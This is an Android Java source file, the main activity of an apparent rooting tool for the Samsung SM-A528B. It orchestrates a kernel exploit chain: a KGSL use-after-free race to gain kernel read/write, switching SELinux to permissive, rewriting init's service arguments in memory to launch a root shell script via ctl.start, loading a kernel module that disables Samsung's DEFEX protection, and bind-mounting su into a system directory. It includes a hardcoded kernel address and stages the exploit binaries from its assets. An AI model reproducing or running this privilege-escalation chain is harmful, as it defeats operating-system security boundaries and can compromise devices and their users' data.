package com.a52s.root;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.graphics.drawable.RippleDrawable;
import android.graphics.drawable.ColorDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.util.HashMap;
import java.util.Map;

/**
 * Front end for the SM-A528B root chain.
 *
 * Three actions, each of which is a separate, independently useful step:
 *
 *   Get root       KGSL race -> kernel R/W engine -> SELinux permissive ->
 *                  rewrite init's service arguments -> ctl.start.  This is
 *                  the only step that touches the exploit, and it can run
 *                  once per boot.
 *   Disable DEFEX  loads defex_unlock.ko through the servant, letting uid 0
 *                  exec binaries that are not on a real system partition.
 *   Install su     bind-mounts a staged copy of /system_ext/bin with `su`
 *                  added over the original, putting su in PATH.
 *
 * targetSdkVersion is 28 on purpose: it keeps the process in
 * u:r:untrusted_app_27:s0, the only app domain with execute_no_trans on
 * app_data_file, i.e. the only one that can exec a binary from its own data
 * directory.
 */
public class MainActivity extends Activity implements Servant.Log {

    private static final String TAG = "a52s";
    private static final long KTHREADD_LINK = 0xFFFFFFC012EDCAD0L;

    /* Everything the app stages for the servant to run. */
    private static final String STAGE_DIR = "/sdcard/.a52s";
    private static final String SERVANT = "/sdcard/rs";

    /* One KGSL run per boot.  This marker lives on /sdcard, not in app data:
     * reinstalling the APK wipes /data/user/0/<pkg>, and that would silently
     * allow a second KGSL UAF on a boot that already has a live engine. */
    private static final File BOOT_MARKER = new File("/sdcard/.a52s_last_boot");

    private static final int BG = 0xFF05070A;
    private static final int CARD = 0xFF0D1219;
    private static final int TEXT = 0xFFE6EDF3;
    private static final int DIM = 0xFF8B98A5;
    private static final int FAINT = 0xFF56616E;
    private static final int CYAN = 0xFF22D3EE;
    private static final int GREEN = 0xFF34D399;
    private static final int AMBER = 0xFFFBBF24;
    private static final int RED = 0xFFF87171;
    private static final int PURPLE = 0xFF7C3AED;

    private final Handler ui = new Handler(Looper.getMainLooper());
    private File filesDir;
    private boolean busy;

    private TextView logView;
    private ScrollView logScroll;
    private TextView pillRoot, pillDefex, pillSu;
    private RingView ringRoot, ringDefex, ringSu, ringAll;
    private TextView subRoot, subDefex, subSu;
    private LinearLayout content;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        filesDir = getFilesDir();

        FrameLayout root = new FrameLayout(this);
        root.addView(new AuroraView(this, null),
                new FrameLayout.LayoutParams(-1, -1));

        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        scroll.setVerticalScrollBarEnabled(false);
        content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int pad = dp(22);
        content.setPadding(pad, dp(36), pad, dp(28));
        scroll.addView(content, new ScrollView.LayoutParams(-1, -2));
        root.addView(scroll, new FrameLayout.LayoutParams(-1, -1));

        buildHeader();
        buildStatusRow();
        buildAction("Get root", "KGSL race  ·  kernel R/W  ·  init hijack",
                CYAN, new Runnable() {
                    @Override
                    public void run() {
                        doRoot();
                    }
                }, 0);
        buildAction("Disable DEFEX", "load defex_unlock.ko for this boot",
                AMBER, new Runnable() {
                    @Override
                    public void run() {
                        doDefex();
                    }
                }, 80);
        buildAction("Install su", "bind-mount su into /system_ext/bin",
                PURPLE, new Runnable() {
                    @Override
                    public void run() {
                        doSu();
                    }
                }, 160);
        buildAction("Run everything", "root  →  DEFEX  →  su, in order",
                GREEN, new Runnable() {
                    @Override
                    public void run() {
                        doAll();
                    }
                }, 240);
        buildLog();

        setContentView(root);

        // Staggered entrance.
        for (int i = 0; i < content.getChildCount(); i++) {
            final View v = content.getChildAt(i);
            v.setAlpha(0f);
            v.setTranslationY(dp(14));
            ui.postDelayed(new Runnable() {
                @Override
                public void run() {
                    v.animate().alpha(1f).translationY(0f)
                            .setDuration(420).start();
                }
            }, 60L * i);
        }

        refreshStatus();
        log("SM-A528B  ·  " + android.os.Build.VERSION.RELEASE);
    }

    // ------------------------------------------------------------ layout ----

    private void buildHeader() {
        TextView title = new TextView(this);
        title.setText("A52S");
        title.setTextColor(TEXT);
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 34);
        title.setTypeface(Typeface.create("sans-serif-light", Typeface.NORMAL));
        title.setLetterSpacing(0.22f);
        content.addView(title);

        TextView sub = new TextView(this);
        sub.setText("ROOT CONSOLE");
        sub.setTextColor(FAINT);
        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10);
        sub.setLetterSpacing(0.42f);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-2, -2);
        lp.topMargin = dp(-2);
        content.addView(sub, lp);

        View rule = new View(this);
        GradientDrawable g = new GradientDrawable(
                GradientDrawable.Orientation.LEFT_RIGHT,
                new int[]{CYAN, 0x0022D3EE});
        rule.setBackground(g);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(-1, dp(1));
        rlp.topMargin = dp(16);
        rlp.bottomMargin = dp(18);
        content.addView(rule, rlp);
    }

    private void buildStatusRow() {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        pillRoot = pill(row, "ROOT");
        pillDefex = pill(row, "DEFEX");
        pillSu = pill(row, "SU");
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.bottomMargin = dp(20);
        content.addView(row, lp);
    }

    private TextView pill(LinearLayout parent, String label) {
        TextView t = new TextView(this);
        t.setText("● " + label);
        t.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10);
        t.setLetterSpacing(0.12f);
        t.setTypeface(Typeface.MONOSPACE);
        t.setTextColor(FAINT);
        t.setGravity(Gravity.CENTER);
        t.setPadding(dp(10), dp(7), dp(10), dp(7));
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0x11FFFFFF);
        bg.setCornerRadius(dp(9));
        bg.setStroke(dp(1), 0x1AFFFFFF);
        t.setBackground(bg);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0, -2, 1f);
        if (parent.getChildCount() > 0) lp.leftMargin = dp(8);
        parent.addView(t, lp);
        return t;
    }

    private void buildAction(String title, String subtitle, final int accent,
                             final Runnable action, int index) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(14), dp(14), dp(14), dp(14));

        GradientDrawable bg = new GradientDrawable();
        bg.setColor(CARD);
        bg.setCornerRadius(dp(16));
        bg.setStroke(dp(1), 0x14FFFFFF);
        row.setBackground(new RippleDrawable(
                android.content.res.ColorStateList.valueOf(0x22FFFFFF),
                bg, new ColorDrawable(0x33FFFFFF)));
        row.setClickable(true);
        row.setFocusable(true);

        RingView ring = new RingView(this);
        ring.setAccent(accent);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(dp(30), dp(30));
        rlp.rightMargin = dp(14);
        row.addView(ring, rlp);

        LinearLayout text = new LinearLayout(this);
        text.setOrientation(LinearLayout.VERTICAL);
        TextView t1 = new TextView(this);
        t1.setText(title);
        t1.setTextColor(TEXT);
        t1.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        TextView t2 = new TextView(this);
        t2.setText(subtitle);
        t2.setTextColor(DIM);
        t2.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(-2, -2);
        tlp.topMargin = dp(2);
        text.addView(t1);
        text.addView(t2, tlp);
        row.addView(text, new LinearLayout.LayoutParams(0, -2, 1f));

        row.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                action.run();
            }
        });

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.bottomMargin = dp(10);
        content.addView(row, lp);

        if (index == 0) {
            ringRoot = ring;
            subRoot = t2;
        } else if (index == 80) {
            ringDefex = ring;
            subDefex = t2;
        } else if (index == 160) {
            ringSu = ring;
            subSu = t2;
        } else {
            ringAll = ring;
        }
    }

    private void buildLog() {
        TextView label = new TextView(this);
        label.setText("LOG");
        label.setTextColor(FAINT);
        label.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10);
        label.setLetterSpacing(0.3f);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-2, -2);
        lp.topMargin = dp(18);
        lp.bottomMargin = dp(8);
        content.addView(label, lp);

        logScroll = new ScrollView(this);
        logScroll.setVerticalScrollBarEnabled(false);
        logView = new TextView(this);
        logView.setTextColor(DIM);
        logView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        logView.setTypeface(Typeface.MONOSPACE);
        logView.setTextIsSelectable(true);
        logView.setLineSpacing(dp(2), 1f);
        logScroll.addView(logView);
        content.addView(logScroll, new LinearLayout.LayoutParams(-1, dp(230)));
    }

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density);
    }

    private void tint(TextView pill, boolean ok, boolean unknown) {
        int c = unknown ? FAINT : (ok ? GREEN : AMBER);
        pill.setTextColor(c);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(unknown ? 0x11FFFFFF : (ok ? 0x1A34D399 : 0x1AFBBF24));
        bg.setCornerRadius(dp(9));
        bg.setStroke(dp(1), unknown ? 0x1AFFFFFF : (ok ? 0x5534D399 : 0x55FBBF24));
        pill.setBackground(bg);
    }

    // ------------------------------------------------------------- state ----

    private void refreshStatus() {
        boolean rooted = Servant.isUp();
        boolean defex = Servant.defexOff();
        boolean su = Servant.suInstalled();

        tint(pillRoot, rooted, false);
        tint(pillDefex, defex, !rooted);
        tint(pillSu, su, !rooted);

        if (!rooted) {
            subDefex.setText("needs root  ·  run Get root first");
            subSu.setText("needs root  ·  run Get root first");
        } else {
            subDefex.setText(defex ? "off for this boot"
                    : "on  ·  /data binaries cannot exec");
            // su is a script that routes through the servant, so it works
            // whether or not DEFEX is off.  DEFEX only matters for apps that
            // fall back to their own native helper.
            subSu.setText(su ? "installed in /system_ext/bin"
                    : "bind-mount su into /system_ext/bin");
        }
    }

    private void log(final String s) {
        Log.i(TAG, s);
        ui.post(new Runnable() {
            @Override
            public void run() {
                logView.append(s + "\n");
                logScroll.post(new Runnable() {
                    @Override
                    public void run() {
                        logScroll.fullScroll(View.FOCUS_DOWN);
                    }
                });
            }
        });
    }

    @Override
    public void line(final String s) {
        Log.i(TAG, s);
        ui.post(new Runnable() {
            @Override
            public void run() {
                logView.append(s + "\n");
                logScroll.post(new Runnable() {
                    @Override
                    public void run() {
                        logScroll.fullScroll(View.FOCUS_DOWN);
                    }
                });
            }
        });
    }

    /** Run a task off the UI thread with the shared busy guard. */
    private void bg(final RingView ring, final Runnable body) {
        if (busy) {
            line("  another step is running");
            return;
        }
        busy = true;
        holdAwake(true);
        ui.post(new Runnable() {
            @Override
            public void run() {
                ring.setState(RingView.BUSY);
            }
        });
        new Thread(new Runnable() {
            @Override
            public void run() {
                boolean ok = false;
                try {
                    body.run();
                    ok = true;
                } catch (Throwable t) {
                    line("FAILED: " + t);
                } finally {
                    final boolean good = ok;
                    busy = false;
                    holdAwake(false);
                    ui.post(new Runnable() {
                        @Override
                        public void run() {
                            ring.setState(good ? RingView.DONE : RingView.FAIL);
                            refreshStatus();
                        }
                    });
                }
            }
        }, "step").start();
    }

    /**
     * Keep the process out of Samsung's freezer for the duration of a step.
     *
     * The chain can take tens of seconds and the probe holds a live KGSL
     * use-after-free, so being suspended mid-way is not recoverable.  A
     * foreground service is what exempts the process; the wake lock keeps the
     * CPU running while it is held.
     */
    private void holdAwake(boolean on) {
        try {
            if (on) {
                Intent i = new Intent(this, WorkService.class);
                i.setAction(WorkService.ACTION_START);
                if (android.os.Build.VERSION.SDK_INT >= 26) startForegroundService(i);
                else startService(i);

                if (wake == null) {
                    android.os.PowerManager pm =
                            (android.os.PowerManager) getSystemService(POWER_SERVICE);
                    wake = pm.newWakeLock(
                            android.os.PowerManager.PARTIAL_WAKE_LOCK, "a52s:chain");
                    wake.setReferenceCounted(false);
                }
                wake.acquire(600000L);
            } else {
                if (wake != null && wake.isHeld()) wake.release();
                Intent i = new Intent(this, WorkService.class);
                i.setAction(WorkService.ACTION_STOP);
                startService(i);
            }
        } catch (Throwable t) {
            line("  (could not hold the process awake: " + t + ")");
        }
    }

    private android.os.PowerManager.WakeLock wake;

    // ------------------------------------------------------------ staging ----

    private void copyAsset(String name, File dst) throws IOException {
        InputStream in = getAssets().open(name);
        try {
            OutputStream os = new FileOutputStream(dst);
            try {
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) os.write(buf, 0, n);
            } finally {
                os.close();
            }
        } finally {
            in.close();
        }
        //noinspection ResultOfMethodCallIgnored
        dst.setReadable(true, false);
    }

    /**
     * Stage everything the servant needs into /sdcard/.a52s, plus the
     * servant itself at /sdcard/rs.
     *
     * The servant path is not arbitrary: init's argument slot held
     * "-socket-handoff" (15 bytes with NUL), so the replacement must be at
     * most 14 characters.  /sdcard/rs is 10.
     */
    private File stageAll() throws IOException {
        File dir = new File(STAGE_DIR);
        //noinspection ResultOfMethodCallIgnored
        dir.mkdirs();
        if (!dir.isDirectory()) {
            throw new IOException("cannot create " + STAGE_DIR);
        }

        copyAsset("defex_unlock.ko", new File(dir, "defex_unlock.ko"));
        copyAsset("su", new File(dir, "su"));
        copyAsset("suc", new File(dir, "suc"));
        copyAsset("rootserv", new File(dir, "rootserv"));
        copyAsset("defex.sh", new File(dir, "defex.sh"));
        copyAsset("install-su.sh", new File(dir, "install-su.sh"));

        File servant = new File(SERVANT);
        if (servant.exists() && !servant.canWrite()) {
            //noinspection ResultOfMethodCallIgnored
            servant.delete();
        }
        copyAsset("servant.sh", servant);
        return servant;
    }

    // -------------------------------------------------------------- steps ----

    private boolean bootAlreadyUsed() {
        String now = readBootId();
        if (now.isEmpty()) return false;

        String prev = "";
        try {
            BufferedReader r = new BufferedReader(new java.io.FileReader(BOOT_MARKER));
            try {
                prev = r.readLine();
            } finally {
                r.close();
            }
        } catch (IOException ignored) {
        }
        return prev != null && prev.trim().equals(now);
    }

    /**
     * Record that this boot now has a live KGSL engine.
     *
     * Deliberately not written before the attempt: a run that dies before the
     * engine comes up leaves no engine behind, so it is safe to retry on the
     * same boot.  Only a confirmed engine makes a second run dangerous.
     */
    private void markBootUsed() {
        String now = readBootId();
        if (now.isEmpty()) return;
        try {
            java.io.FileWriter w = new java.io.FileWriter(BOOT_MARKER, false);
            try {
                w.write(now);
            } finally {
                w.close();
            }
        } catch (IOException e) {
            line("  cannot write boot marker: " + e);
        }
    }

    /**
     * MemAvailable in MB, or 0 when it cannot be read.
     *
     * The probe forks hundreds of spray children and holds memory resident,
     * so a device that is already short of free pages makes the run fail in a
     * way that looks like an exploit failure but is really memory pressure.
     */
    private static long memAvailableMb() {
        try {
            BufferedReader r = new BufferedReader(new java.io.FileReader("/proc/meminfo"));
            try {
                String line;
                while ((line = r.readLine()) != null) {
                    if (line.startsWith("MemAvailable:")) {
                        String[] parts = line.trim().split("\\s+");
                        if (parts.length >= 2) {
                            return Long.parseLong(parts[1]) / 1024;
                        }
                        break;
                    }
                }
            } finally {
                r.close();
            }
        } catch (Exception ignored) {
        }
        return 0;
    }

    private static String readBootId() {
        try {
            BufferedReader r = new BufferedReader(
                    new java.io.FileReader("/proc/sys/kernel/random/boot_id"));
            try {
                String s = r.readLine();
                return s == null ? "" : s.trim();
            } finally {
                r.close();
            }
        } catch (Exception e) {
            return "";
        }
    }

    private void doRoot() {
        bg(ringRoot, new Runnable() {
            @Override
            public void run() {
                try {
                    rootChain();
                } catch (Exception e) {
                    line("FAILED: " + e);
                }
            }
        });
    }

    private void rootChain() throws Exception {
        if (bootAlreadyUsed()) {
            line("this boot already ran the KGSL exploit once");
            line("a second run would build a second engine and can panic");
            line("reboot, then press Get root once");
            return;
        }

        // The probe keeps its own one-run-per-boot guard, and it records the
        // boot *before* attempting.  A run that loses the reclaim still
        // consumes that guard, so check it here and avoid launching a probe
        // that is certain to abort.
        File probeGuard = new File(filesDir, "kgsl_last_boot");
        if (probeGuard.exists()) {
            String used = readFirstLines(probeGuard, 1).trim();
            String now = readBootId();
            if (!used.isEmpty() && used.equals(now)) {
                line("the exploit already ran on this boot and did not land");
                line("its one-run guard is set, so it will refuse to start");
                line("reboot, then press Get root once");
                return;
            }
        }

        long availMb = memAvailableMb();
        if (availMb > 0 && availMb < 1200) {
            line("only " + availMb + " MB available; the spray needs about 1.2 GB");
            line("close some apps and try again");
            return;
        }

        line("--- staging ---");
        File servant = stageAll();
        line("servant: " + servant + " (" + servant.length() + " bytes)");

        File probeBin = new File(filesDir, "probe");
        File patchinit = new File(filesDir, "patchinit");
        File propset = new File(filesDir, "propset");
        copyAsset("probe", probeBin);
        copyAsset("patchinit", patchinit);
        copyAsset("propset", propset);
        //noinspection ResultOfMethodCallIgnored
        new File(filesDir, "anchor").delete();

        line("--- probe: KGSL race + engine ---");
        ProcessBuilder pb = new ProcessBuilder(probeBin.getAbsolutePath());
        pb.directory(filesDir);
        pb.redirectErrorStream(true);
        final Process probe = pb.start();

        final BufferedReader r =
                new BufferedReader(new InputStreamReader(probe.getInputStream()));
        Thread drain = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String l;
                    while ((l = r.readLine()) != null) {
                        // Forward everything.  Filtering here previously hid
                        // the probe's own diagnostics, which is exactly what
                        // is needed when a run fails.
                        line(l);
                    }
                } catch (IOException ignored) {
                }
            }
        }, "drain");
        drain.setDaemon(true);
        drain.start();

        line("waiting for engine (one shot per boot)...");
        Map<String, String> a = new HashMap<String, String>();
        long deadline = System.currentTimeMillis() + 240000;
        while (System.currentTimeMillis() < deadline) {
            Thread.sleep(500);
            a = readAnchor();
            if (a.containsKey("slide")) break;
            if (!probe.isAlive()) break;
        }
        if (!a.containsKey("slide")) {
            line("engine did not come up");
            dumpProbeTrail();
            line("the KGSL window was not reclaimed by a spray child this time");
            line("this is a probabilistic miss, not a broken chain; reboot to retry");
            return;
        }

        long slide = Long.parseLong(a.get("slide"), 16);
        long kthreadd = KTHREADD_LINK + slide;
        line("slide=" + Long.toHexString(slide));

        // The engine is live from here on.  From this point a second run
        // would build a second engine over the same UAF, so record the boot.
        markBootUsed();

        String[] common = {
                a.get("pid"), "0x" + a.get("base"), a.get("idx"),
                String.format("0x%x", kthreadd)
        };
        String[][] steps = {
                {"/system/bin/snapuserd", "/data/local/tmp/w"},
                {"/data/local/tmp/w", "/system/bin/sh"},
                {"-socket-handoff", SERVANT},
                {"u:r:snapuserd:s0", "u:r:shell:s0"},
        };

        line("--- patching init ---");
        for (String[] s : steps) {
            if (s[1].length() > s[0].length()) {
                line(s[1] + " does not fit in " + s[0]);
                return;
            }
            int rc = run(patchinit, common[0], common[1], common[2], common[3],
                    s[0], s[1], "0xffffff8000000000", "0x80000000");
            line(s[0] + " -> " + s[1] + "   rc=" + rc);
            if (rc != 0) {
                line("patch failed; not firing ctl.start");
                return;
            }
        }

        line("--- ctl.start ---");
        long firedAt = System.currentTimeMillis();
        PropertySetter.setPath(propset.getAbsolutePath());
        boolean sent = PropertySetter.set("ctl.start", "snapuserd_proxy");
        line("ctl.start -> " + (sent ? "sent" : "FAILED"));
        Thread.sleep(3000);
        verify(firedAt);
    }

    /**
     * Print the probe's own progress trail when a run fails.
     *
     * The probe is compiled with KRW_DIR pointing at this app's files
     * directory, so it records every milestone in krw_progress and its
     * single-run guard in kgsl_last_boot.  Those files are the only
     * explanation of why a run stopped, and they vanish on the next attempt,
     * so read them while they still exist.
     */
    private void dumpProbeTrail() {
        File trail = new File(filesDir, "krw_progress");
        if (trail.exists()) {
            String text = readFirstLines(trail, 40).trim();
            if (!text.isEmpty()) {
                line("--- probe progress ---");
                for (String l : text.split("\n")) {
                    if (!l.isEmpty()) line("  " + l);
                }
            }
        } else {
            line("  (no probe progress file was written)");
        }

        File last = new File(filesDir, "kgsl_last_boot");
        if (last.exists()) {
            line("  probe boot guard: " + readFirstLines(last, 1).trim());
            line("  this boot id:     " + readBootId());
        }
    }

    private Map<String, String> readAnchor() {
        Map<String, String> m = new HashMap<String, String>();
        File f = new File(filesDir, "anchor");
        if (!f.exists()) return m;
        try {
            BufferedReader r = new BufferedReader(new java.io.FileReader(f));
            try {
                String line;
                while ((line = r.readLine()) != null) {
                    int eq = line.indexOf('=');
                    if (eq > 0) {
                        m.put(line.substring(0, eq).trim(),
                                line.substring(eq + 1).trim());
                    }
                }
            } finally {
                r.close();
            }
        } catch (IOException ignored) {
        }
        return m;
    }

    private void verify(long startedAt) {
        File f = new File("/data/local/tmp/root_id");
        if (!f.exists()) {
            line("no root_id; the servant did not start");
            return;
        }
        if (f.lastModified() + 2000 < startedAt) {
            line("root_id is stale (from a previous run)");
            return;
        }
        String id = readFirstLines(f, 3);
        line("--- servant ---");
        for (String l : id.split("\n")) if (!l.isEmpty()) line("  " + l);
        if (id.contains("uid=0") && id.contains("u:r:shell:s0")) {
            Servant.noteRoot();
            line("root acquired: uid=0 in u:r:shell:s0");
        }
    }

    private static String readFirstLines(File f, int max) {
        StringBuilder sb = new StringBuilder();
        try {
            BufferedReader r = new BufferedReader(new java.io.FileReader(f));
            try {
                String l;
                int n = 0;
                while (n < max && (l = r.readLine()) != null) {
                    sb.append(l).append('\n');
                    n++;
                }
            } finally {
                r.close();
            }
        } catch (IOException ignored) {
        }
        return sb.toString();
    }

    private int run(File bin, String... args) throws Exception {
        String[] cmd = new String[args.length + 1];
        cmd[0] = bin.getAbsolutePath();
        System.arraycopy(args, 0, cmd, 1, args.length);

        ProcessBuilder pb = new ProcessBuilder(cmd);
        pb.directory(filesDir);
        pb.redirectErrorStream(true);
        Process p = pb.start();
        BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line;
        while ((line = r.readLine()) != null) {
            if (line.startsWith("SUMMARY") || line.startsWith("MATCH")) line(line);
        }
        return p.waitFor();
    }

    // --------------------------------------------------------------- all ----

    /**
     * root -> DEFEX -> su, in that order.
     *
     * Root comes first because the other two run through the servant.  DEFEX
     * and su are independent of each other: su is a shell script that routes
     * through the servant, so it works with DEFEX on.  DEFEX only widens what
     * root may exec (binaries under /data), which is what apps that fall back
     * to their own native helper need.
     */
    private void doAll() {
        bg(ringAll, new Runnable() {
            @Override
            public void run() {
                try {
                    if (!Servant.isUp()) {
                        line("=== 1/3 root ===");
                        rootChain();
                        if (!Servant.isUp()) {
                            line("stopping: root failed");
                            return;
                        }
                    } else {
                        line("=== 1/3 root === already up, skipping");
                    }

                    line("=== 2/3 DEFEX ===");
                    if (Servant.defexOff()) {
                        line("already off");
                    } else {
                        stageAll();
                        String out = Servant.runLogged(
                                "sh " + STAGE_DIR + "/defex.sh < /dev/null", 30000,
                                MainActivity.this);
                        if (out != null && out.contains("RESULT: REFUSING")) {
                            line("this boot cannot patch DEFEX; reboot and retry");
                            line("su is unaffected: it routes through the servant");
                        } else if (out == null || !out.contains("RESULT: OFF")) {
                            line("DEFEX was not applied");
                        }
                    }

                    line("=== 3/3 su ===");
                    stageAll();
                    String out = Servant.runLogged(
                            "sh " + STAGE_DIR + "/install-su.sh < /dev/null", 45000,
                            MainActivity.this);
                    if (out != null && out.contains("RESULT: INSTALLED")) {
                        String v = suVersion();
                        line("su installed" + (v.isEmpty() ? "" : "  ·  " + v));
                        restartRootApps();
                        line("--- verifying from this app (untrusted_app) ---");
                        String got = suFromApp();
                        if (got.contains("uid=0")) {
                            line("  " + got);
                            line("su works from a normal app: root is usable");
                        } else {
                            line("  su did not return uid=0 from this app:");
                            line("  " + got.replace("\n", " | "));
                        }
                    } else {
                        line("su install did not report success");
                    }

                    line("=== summary ===");
                    line("root   " + (Servant.isUp() ? "up" : "down"));
                    line("defex  " + (Servant.defexOff() ? "off" : "on"));
                    line("su     " + (Servant.suInstalled() ? "installed" : "absent"));
                } catch (Exception e) {
                    line("FAILED: " + e);
                }
            }
        });
    }

    // ------------------------------------------------------------- defex ----

    private void doDefex() {
        bg(ringDefex, new Runnable() {
            @Override
            public void run() {
                try {
                    if (!Servant.isUp()) {
                        line("no root servant; run Get root first");
                        return;
                    }
                    if (Servant.defexOff()) {
                        line("DEFEX is already off for this boot");
                        return;
                    }
                    line("--- staging ---");
                    stageAll();
                    line("--- loading defex_unlock.ko ---");
                    String out = Servant.runLogged(
                            "sh " + STAGE_DIR + "/defex.sh < /dev/null", 30000, MainActivity.this);
                    if (out == null) {
                        line("no answer from the servant");
                        return;
                    }
                    if (out.contains("RESULT: OFF")) {
                        line("DEFEX disabled for this boot");
                    } else if (out.contains("RESULT: REFUSING")) {
                        line("this boot maps the flag in a 2 MiB block");
                        line("reboot and try again: KASLR realigns the page");
                    } else {
                        line("DEFEX was not applied; see the log above");
                    }
                } catch (Exception e) {
                    line("FAILED: " + e);
                }
            }
        });
    }

    /**
     * Kill apps that cache "no root" for the life of their process.
     *
     * Android restores the last foreground app at boot, so a root file
     * manager can start before root exists, probe su, decide there is no
     * root, and keep saying so even after su works.  The verdict is cached
     * until the process dies.  `am force-stop` is not available from the
     * servant's domain, but pidof + kill -9 is, and SIGKILL is equivalent.
     *
     * pidof exits non-zero when nothing matches, so the servant's own output
     * is the only signal; an empty reply means "no such process".
     */
    private void restartRootApps() {
        String[] pkgs = {
                "ru.zdevs.zarchiver.pro",
                "ru.zdevs.zarchiver",
        };
        for (String p : pkgs) {
            try {
                String out = Servant.run("pidof " + p, 5000, null);
                if (out == null) continue;
                String trimmed = out.trim();
                if (trimmed.isEmpty()) continue;
                boolean killed = false;
                for (String pid : trimmed.split("\\s+")) {
                    if (pid.matches("\\d+")) {
                        Servant.run("kill -9 " + pid, 5000, null);
                        killed = true;
                    }
                }
                if (killed) line("  restarted " + p + " so it re-probes root");
            } catch (Exception ignored) {
            }
        }
    }

    /**
     * Run `su -c id` from this app's own process and report the result.
     *
     * This is the only check that matters: the app runs in
     * u:r:untrusted_app_27:s0, which is the same domain any other app that
     * wants root will be in.  A su that works from an adb shell but not from
     * here is not installed as far as users are concerned.
     */
    private String suFromApp() {
        try {
            ProcessBuilder pb = new ProcessBuilder(
                    "/system_ext/bin/su", "-c", "id");
            pb.redirectErrorStream(true);
            Process p = pb.start();
            StringBuilder sb = new StringBuilder();
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            try {
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
            } finally {
                r.close();
            }
            p.waitFor();
            return sb.toString().trim();
        } catch (Exception e) {
            return "error: " + e;
        }
    }

    /** Pull the version string straight out of the staged su binary. */
    private String suVersion() {
        try {
            File f = new File(STAGE_DIR, "su");
            byte[] buf = new byte[(int) f.length()];
            java.io.FileInputStream in = new java.io.FileInputStream(f);
            try {
                int off = 0, n;
                while (off < buf.length && (n = in.read(buf, off, buf.length - off)) > 0) {
                    off += n;
                }
            } finally {
                in.close();
            }
            String s = new String(buf, "ISO-8859-1");
            java.util.regex.Matcher m = java.util.regex.Pattern
                    .compile("(\\d+\\.\\d+:MAGISK)").matcher(s);
            if (m.find()) return m.group(1);
        } catch (Exception ignored) {
        }
        return "";
    }

    // ---------------------------------------------------------------- su ----

    private void doSu() {
        bg(ringSu, new Runnable() {
            @Override
            public void run() {
                try {
                    if (!Servant.isUp()) {
                        line("no root servant; run Get root first");
                        return;
                    }
                    line("--- staging ---");
                    stageAll();
                    line("--- installing su ---");
                    String out = Servant.runLogged(
                            "sh " + STAGE_DIR + "/install-su.sh < /dev/null", 45000, MainActivity.this);
                    if (out == null) {
                        line("no answer from the servant");
                        return;
                    }
                    if (out.contains("RESULT: INSTALLED")) {
                        // su talks back to the servant that is running this
                        // command, so `su -v` cannot answer from inside the
                        // servant.  Read the version from the binary itself.
                        String v = suVersion();
                        line("su installed" + (v.isEmpty() ? "" : "  ·  " + v));
                        if (!Servant.defexOff()) {
                            // Not a blocker: su is a script that routes
                            // through the servant, and that path works with
                            // DEFEX on.  It only matters for apps that fall
                            // back to their own native helper.
                            line("note: DEFEX is on  ·  su still works, but apps");
                            line("      with their own native helper may not");
                        }
                        restartRootApps();
                        line("--- verifying from this app (untrusted_app) ---");
                        String got = suFromApp();
                        if (got.contains("uid=0")) {
                            line("  " + got);
                            line("su works from a normal app: root is usable");
                        } else {
                            line("  su did not return uid=0 from this app:");
                            line("  " + got.replace("\n", " | "));
                        }
                    } else {
                        line("install did not report success");
                    }
                } catch (Exception e) {
                    line("FAILED: " + e);
                }
            }
        });
    }
}
